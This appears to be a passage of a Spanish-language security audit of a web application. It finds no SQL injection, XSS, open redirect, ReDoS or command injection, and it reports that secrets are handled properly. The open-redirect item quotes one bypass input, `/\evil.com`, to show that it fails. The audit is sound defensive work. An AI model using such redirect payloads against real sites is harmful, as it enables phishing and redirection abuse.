- **SQL crudo.** Todas las llamadas con plantilla etiquetada (`$queryRaw`/`$executeRaw`) parametrizan los valores. Las `…Unsafe` usan texto constante con parámetros posicionales (`$1::text[]`); los únicos identificadores interpolados son constantes del código (`TRIGGER_TABLES`, lista de `delete-project.service.ts:166`, `GUARD_TRIGGERS` del script de limpieza) o nombres leídos de `pg_catalog` y validados por `ident()` (`users.service.ts:73-76`). `Prisma.join(ids)` en `import.service.ts:93` parametriza. Sin inyección SQL.
- **Migraciones y triggers.** Sin `SECURITY DEFINER`, `GRANT`/`REVOKE`, creación de roles, extensiones ni `EXECUTE` dinámico.
- **Redirección abierta en login.** `safeCallback` (`login/page.tsx:12-14`) exige `/` inicial y rechaza `//`. Variantes como `/\evil.com` no escapan: el callback `redirect` por defecto de @auth/core (`init.js:13-19`) antepone `baseUrl` a todo lo que empieza por `/`, de modo que el destino queda siempre en el mismo origen.
- **XSS en React.** Ningún `dangerouslySetInnerHTML`, `innerHTML`, `eval` ni `new Function` en `src`. Los `href`/`src` dinámicos son rutas internas generadas por el servidor (`/api/evidencias/<id>`, `/api/visitas/fotos/<id>`, `/api/equipos/…`), data URLs PNG construidas en el servidor, o `mailto:`/`tel:` con prefijo fijo. No hay campos de URL libre que se pinten como enlace.
- **Inyección en OOXML generado (`xlsx-chart.ts`).** Todo texto variable pasa por `esc()`; opera sobre libros generados por el servidor, no sobre archivos subidos. En los .xlsx generados las fórmulas se construyen solo con referencias de celda y constantes; los textos de usuario se escriben como valores de cadena, que Excel no evalúa.
- **PDF generado (`pdf/writer.ts`).** Todas las cadenas se emiten en hexadecimal (`<…> Tj`, `/Title <FEFF…>`); no es posible romper la sintaxis del PDF con datos de usuario.
- **ReDoS en `tdr-parser.ts`.** Las expresiones aplicadas a líneas del TDR (`NUMBERED`, `TAIL_UNIT_QTY`, `TAIL_QTY_UNIT`, `TERM_RE`, temas) tienen cuantificadores acotados y se aplican tras colapsar espacios; no encontré entrada que las lleve a coste superlineal.
- **Manejo de errores.** `actionError` y `toFailure` solo devuelven al cliente mensajes de errores de negocio, permiso y validación; el resto se relanza y Next lo enmascara en producción. Los mensajes de `resolveKey` que incluyen la clave no llegan al cliente.
- **Comprobación de permisos en route handlers.** Los 17 handlers propios exigen sesión; todos salvo biblioteca y el manual de usuario exigen además un permiso, y los ligados a una OT aplican `canAccessWorkOrder` (evidencias, cronograma, parte diario, legajo). La biblioteca es de lectura para todo usuario autenticado por diseño (la página tampoco exige permiso) y oculta los documentos obsoletos a quien no tiene `library:UPDATE`.
- **Scripts de sistema.** `db.mjs` y `backup.mjs` usan `spawnSync` con vector de argumentos y sin shell; las rutas y el puerto proceden de `.env` o de argumentos del operador. Sin inyección de comandos ni credenciales en la línea de órdenes. PostgreSQL se arranca con `listen_addresses=localhost`.
- **Secretos.** `.env` está en `.gitignore`; `.env.example` no contiene valores reales; `SIGNATURE_SECRET` se exige con 32 caracteres mínimo y sin valor por defecto (`quotes/signature.ts:25-26`); las contraseñas de siembra se exigen con 12 caracteres y no hay ninguna codificada en el código.
